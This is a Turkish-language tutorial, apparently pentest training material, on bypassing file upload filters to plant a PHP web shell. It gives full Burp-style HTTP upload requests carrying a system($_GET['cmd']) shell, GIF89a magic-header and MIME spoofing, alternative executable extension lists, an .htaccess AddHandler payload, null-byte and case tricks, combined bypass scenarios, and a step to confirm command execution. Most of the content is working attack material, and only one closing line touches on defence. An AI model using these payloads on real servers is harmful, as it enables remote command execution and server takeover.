# Unrestricted File Upload: Filtre Atlatma Teknikleri

## Giriş

Dosya yükleme zafiyeti bulunan uygulamalarda, zararlı bir dosyayı **doğrudan** yüklemek her zaman mümkün olmaz. Bazı uzantılar veya MIME türleri **blacklist** ile engellenir, ya da yalnızca belirli türlere **whitelist** ile izin verilir. Bu durumlarda filtreyi bir şekilde **atlatmak (bypass)** gerekir.

Bu bölümde işlenen teknikler:
- MIME Type Bypass
- File Signature (Magic Header) Bypass
- File Extension Bypass
- .htaccess ile uzantı tanımlama
- NULL Byte (%00)
- Büyük/küçük harf duyarlılığı
- Teknikleri birleştirme

---

## 1. MIME Type Bypass

**MIME Type:** Dosyanın türünü belirten ve sunucuya nasıl işleneceğini söyleyen internet standardı. Saldırgan, yanlış MIME türü belirterek güvenlik kontrollerini atlatabilir.
Örnekler: `image/jpeg`, `image/png`, `text/html`, `application/json`.

Bazı uygulamalar, belirli dosya türlerinin yüklenmesini engellemek için yüklenen dosyaların MIME türünü kontrol eder. Ancak MIME türü **değiştirilerek veya manipüle edilerek** bu filtreler atlatılabilir.

### Senaryo

Yalnızca resim dosyalarına izin veren bir uygulamaya `.php` dosyası yüklemeye çalışıldığında **"denied file format"** (reddedilen dosya formatı) hatasıyla karşılaşılır.

Sunucuya gönderilen HTTP POST isteği **Burp Suite Web Proxy** yazılımıyla incelenmiş ve gerekli manipülasyonlar yapılmıştır.

**Saldırganın zararlı PHP dosyasını resim dosyası gibi yüklemeye çalıştığı istek:**

```http
POST / HTTP/1.1
Host: example.com
Content-Length: 354
Cache-Control: max-age=0
Content-Type: multipart/form-data; boundary=----WebKitFormBoundary6CZGdFhAqm0hjeeA
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/124.0.6367.118 Safari/537.36
Accept: text/html,application/xhtml+xml,application/xml;q=0.9,image/avif,image/webp,image/apng,*/*;q=0.8,application/signed-exchange;v=b3;q=0.7
Accept-Encoding: gzip, deflate, br
Accept-Language: tr-TR,tr;q=0.9,en-US;q=0.8,en;q=0.7
Connection: close

------WebKitFormBoundary6CZGdFhAqm0hjeeA
Content-Disposition: form-data; name="input_image"; filename="cmd.php"
Content-Type: text/php

<?php
    if (isset($_GET['cmd'])) {
        system($_GET['cmd']);
    }
?>
------WebKitFormBoundary6CZGdFhAqm0hjeeA
Content-Disposition: form-data; name="submit"


------WebKitFormBoundary6CZGdFhAqm0hjeeA--
```

Saldırgan zararlı bir PHP dosyası yüklemeye çalışıyor. Ancak MIME türü `text/php` olarak belirtildiği için sunucu bu dosyayı kabul etmiyor:

```
Content-Type: text/php
```

MIME türü `image/png` olarak değiştirilip yükleme tekrar denenir:

```
Content-Type: image/png
```

Bu değişiklikle sunucu dosyayı bir resim gibi algılayıp yüklemeye izin verebilir.

> **Kritik nokta:** `Content-Type` değeri **istemci tarafından gönderilir** ve saldırgan tarafından serbestçe değiştirilebilir. Sunucu yalnızca bu değere bakıyorsa (PHP'de `$_FILES['input_image']['type']`), kontrol bu şekilde atlatılır. `mime_content_type` gibi dosyanın **içeriğine** bakan kontroller, header değiştirilerek atlatılamaz; bunlar için bir sonraki bölümdeki **file signature** yöntemi denenir.

İstek gönderildikten sonra zararlı dosyanın **başarıyla yüklendiği** gözlemlenir.

---

## 2. File Signature - Magic Header Bypass

**File signature (magic header):** Bir dosyanın içeriğini tanımlayan belirli bir byte dizisidir. Uygulamalar genellikle dosya türünü belirlemek için bu imzaları kontrol eder. İmza manipüle edilerek bu kontroller atlatılabilir.

**Saldırganın zararlı bir PHP dosyası yüklemeye çalıştığı istek:**

```http
POST / HTTP/1.1
Host: example.com
Content-Length: 354
Cache-Control: max-age=0
Content-Type: multipart/form-data; boundary=----WebKitFormBoundaryiXbT96o7HsUdrZoy
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/124.0.6367.118 Safari/537.36
Accept: text/html,application/xhtml+xml,application/xml;q=0.9,image/avif,image/webp,image/apng,*/*;q=0.8,application/signed-exchange;v=b3;q=0.7
Accept-Encoding: gzip, deflate, br
Accept-Language: tr-TR,tr;q=0.9,en-US;q=0.8,en;q=0.7
Connection: close

------WebKitFormBoundaryiXbT96o7HsUdrZoy
Content-Disposition: form-data; name="input_image"; filename="cmd.php"
Content-Type: text/php

<?php
    if (isset($_GET['cmd'])) {
        system($_GET['cmd']);
    }
?>
------WebKitFormBoundaryiXbT96o7HsUdrZoy
Content-Disposition: form-data; name="submit"


------WebKitFormBoundaryiXbT96o7HsUdrZoy--
```

Sunucu bu isteği **reddeder**. Filtreyi atlatmak için dosyanın başına `GIF89a` eklenir, böylece dosya bir GIF dosyası gibi görünür. (GIF dosyaları `GIF87a` veya `GIF89a` ile başlar; örneklerdeki `;` imzanın parçası değildir.) Sunucu bu imzayı kontrol ediyorsa, dosyayı bir resim olarak algılayıp yüklemeye izin verebilir. Bu, saldırganın zararlı PHP kodunu yüklemesini sağlar.

**cmd.php:**
```
GIF89a;
<?php
    if (isset($_GET['cmd'])) {
        system($_GET['cmd']);
    }
?>
```

**Saldırganın dosya imzasını manipüle edip aynı dosyayı yüklemeye çalıştığı istek:**

```http
POST / HTTP/1.1
Host: example.com
Content-Length: 354
Cache-Control: max-age=0
Content-Type: multipart/form-data; boundary=----WebKitFormBoundaryDZr5C5w7CxV3fYnf
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/124.0.6367.118 Safari/537.36
Accept: text/html,application/xhtml+xml,application/xml;q=0.9,image/avif,image/webp,image/apng,*/*;q=0.8,application/signed-exchange;v=b3;q=0.7
Accept-Encoding: gzip, deflate, br
Accept-Language: tr-TR,tr;q=0.9,en-US;q=0.8,en;q=0.7
Connection: close

------WebKitFormBoundaryDZr5C5w7CxV3fYnf
Content-Disposition: form-data; name="input_image"; filename="cmd.php"
Content-Type: text/php

GIF89a;
<?php
    if (isset($_GET['cmd'])) {
        system($_GET['cmd']);
    }
?>
------WebKitFormBoundaryDZr5C5w7CxV3fYnf
Content-Disposition: form-data; name="submit"


------WebKitFormBoundaryDZr5C5w7CxV3fYnf--
```

İstek gönderildikten sonra zararlı dosyanın **başarıyla yüklendiği** gözlemlenir. Bu örnekte istek kabul edilir çünkü sunucu yalnızca dosyanın **ilk byte'larına** bakmaktadır, `Content-Type` header'ına değil. Sunucu MIME türünü de kontrol ediyorsa, `Content-Type` değerinin de bir resim türüne çevrilmesi gerekir.

---

## 3. File Extension Bypass

### a) Farklı Çalıştırılabilir Uzantıları Kullanma

Her dil için kullanılabilecek uzantılar aşağıdadır. Engellenen uzantıların yerine bunlar konularak, blacklist ile oluşturulmuş filtre atlatılabilir.

| Dil | Kullanılabilecek uzantılar |
|---|---|
| **PHP** | `.php`, `.php2`, `.php3`, `.php4`, `.php5`, `.php6`, `.php7`, `.pht`, `.phtm`, `.phtml`, `.phar` |
| **ASP** | `.asp`, `.aspx`, `.config`, `.ashx`, `.asmx`, `.aspq`, `.axd`, `.cshtm`, `.cshtml`, `.rem`, `.soap`, `.vbhtm`, `.vbhtml`, `.asa`, `.cer` |
| **JSP** | `.jsp`, `.jspx`, `.jsw`, `.jsv`, `.jspf`, `.wss`, `.do`, `.action` |

### b) .htaccess ile Çalıştırılabilir Dosya Uzantısı Ekleme

`.htaccess` dosyası, web sunucularında dizin bazlı yapılandırma ve güvenlik ayarlarını tanımlamak için kullanılır. Bu dosya aracılığıyla özel dosya uzantıları tanımlanarak, bu uzantıların PHP olarak işlenmesi sağlanabilir.

**Adım 1:** İstenen uzantıyla bir web shell dosyası oluşturulup yüklenir. Bu örnekte `.bypass` uzantılı bir dosya oluşturulur:

**cmd.bypass:**
```php
<?php
    if (isset($_GET['cmd'])) {
        system($_GET['cmd']);
    }
?>
```

**Adım 2:** Aynı yükleme formu üzerinden, aynı dizine aşağıdaki satırı içeren bir `.htaccess` dosyası yüklenir. Bundan sonra `.bypass` uzantılı dosyalar PHP olarak işlenir. Bunun için sunucunun `.htaccess` dosyalarına izin vermesi gerekir (Apache'nin `AllowOverride` ayarı):

**.htaccess:**
```
AddHandler application/x-httpd-php .bypass
```

### c) NULL Byte (%00) Karakteri Kullanma

Uzantı kontrolünü atlatmak için dosya adına bir null byte (`%00`) eklenir (ör. `cmd.php%00.jpg`). Kontrol, adın `.jpg` ile bittiğini görür; dosya ise `cmd.php` olarak kaydedilir, çünkü null byte'tan sonraki her şey kesilir. Bu yöntem yalnızca **eski sürümlerde** (PHP 5.3.4 öncesi) çalışır; güncel sistemlerde etkisi yoktur.

### d) Dosya Adı ve Uzantısında Büyük/Küçük Harf Duyarlılığı

Filtre uzantıyı **büyük/küçük harf duyarlı** karşılaştırıyorsa, uzantının `cmd.pHp` şeklinde yazılması kontrolü atlatabilir. Ancak Linux üzerindeki Apache gibi sunucular da uzantıyı büyük/küçük harf duyarlı eşleştirir; bu yüzden dosya yüklenebilir ama PHP olarak çalıştırılmayabilir. Bu yöntem çoğunlukla **Windows sunucularında** işe yarar.

---

## 4. Teknikleri Birleştirme

Uygulamalar nadiren tek bir kontrole güvenir; uzantıyı, MIME türünü ve dosya imzasını **birlikte** kontrol edebilirler. Bu durumda yukarıdaki teknikler **bir istekte birlikte** kullanılır.

Hangi kontrollerin var olduğunu bulmak için: isteği Burp Suite'te tekrar gönderip **tek seferde bir şeyi** değiştirin — önce `Content-Type`, sonra uzantı, en son dosyanın ilk byte'ları. Alan adı (`name`) ve isteğin geri kalanı aynı kalır; yalnızca `filename`, `Content-Type` ve dosya içeriği değişir.

### Senaryo 1
**Kontrol:** `.php` uzantısı engelli, yalnızca resim MIME türlerine izin veriliyor.

**Atlatma yöntemi:** Başka bir çalıştırılabilir uzantı, bir resim MIME türüyle birlikte:

```
Content-Disposition: form-data; name="input_image"; filename="cmd.phtml"
Content-Type: image/jpeg
```

### Senaryo 2
**Kontrol:** Uzantı ve MIME türünün yanında dosya imzası da kontrol ediliyor.

**Atlatma yöntemi:** Uzantı ve MIME türü değiştirilir, dosyanın başına bir resim imzası konur:

```
Content-Disposition: form-data; name="input_image"; filename="cmd.pht"
Content-Type: image/gif

GIF89a;
<?php system($_GET['cmd']); ?>
```

### Senaryo 3
**Kontrol:** `.php` ve `.phtml` uzantıları engelli, MIME türü kontrol ediliyor.

**Atlatma yöntemi:** Listeden başka bir PHP uzantısı denenir, MIME türü bir resim türüne ayarlanır:

```
Content-Disposition: form-data; name="input_image"; filename="cmd.php3"
Content-Type: image/png
```

### Son Doğrulama

Yüklenen dosya her zaman çalışmaz: sunucu her uzantıyı PHP olarak işlemeyebilir. Yüklenen dosyayı tarayıcıda açıp komutun çalışıp çalışmadığını kontrol edin; çalışmıyorsa listeden başka bir uzantı deneyin.

**Örnek:** Dosya `uploads/cmd.phtml` olarak yüklendiyse, `http://example.com/uploads/cmd.phtml?cmd=id` açılır; komut çıktısı sayfada görünüyorsa dosya PHP olarak çalışıyor demektir.

## Hızlı Özet

| Teknik | Ne değiştirilir? | Atlattığı kontrol |
|---|---|---|
| **MIME Type Bypass** | `Content-Type` header'ı | Yalnızca `Content-Type` değerine bakan kontroller |
| **File Signature Bypass** | Dosyanın başına magic header (ör. `GIF89a`) eklenir | Dosyanın ilk byte'larına bakan kontroller |
| **Extension Bypass** | Uzantı, aynı dilin alternatif bir uzantısıyla değiştirilir | Blacklist ile engellenen uzantılar |
| **.htaccess** | Yeni uzantı sunucuya PHP olarak tanıtılır | Sunucunun o uzantıyı tanımaması |
| **NULL Byte (%00)** | Dosya adına `%00` eklenir | Eski PHP sürümlerindeki (<5.3.4) uzantı kontrolü |
| **Case sensitivity** | Uzantı karışık harfle yazılır (`cmd.pHp`) | Büyük/küçük harf duyarlı kontroller (çoğunlukla Windows) |

**En güçlü savunma yanılgısı:** Tek bir kontrol türüne (sadece uzantı **veya** sadece MIME türü **veya** sadece imza) güvenmek — çünkü her biri ayrı ayrı atlatılabilir.
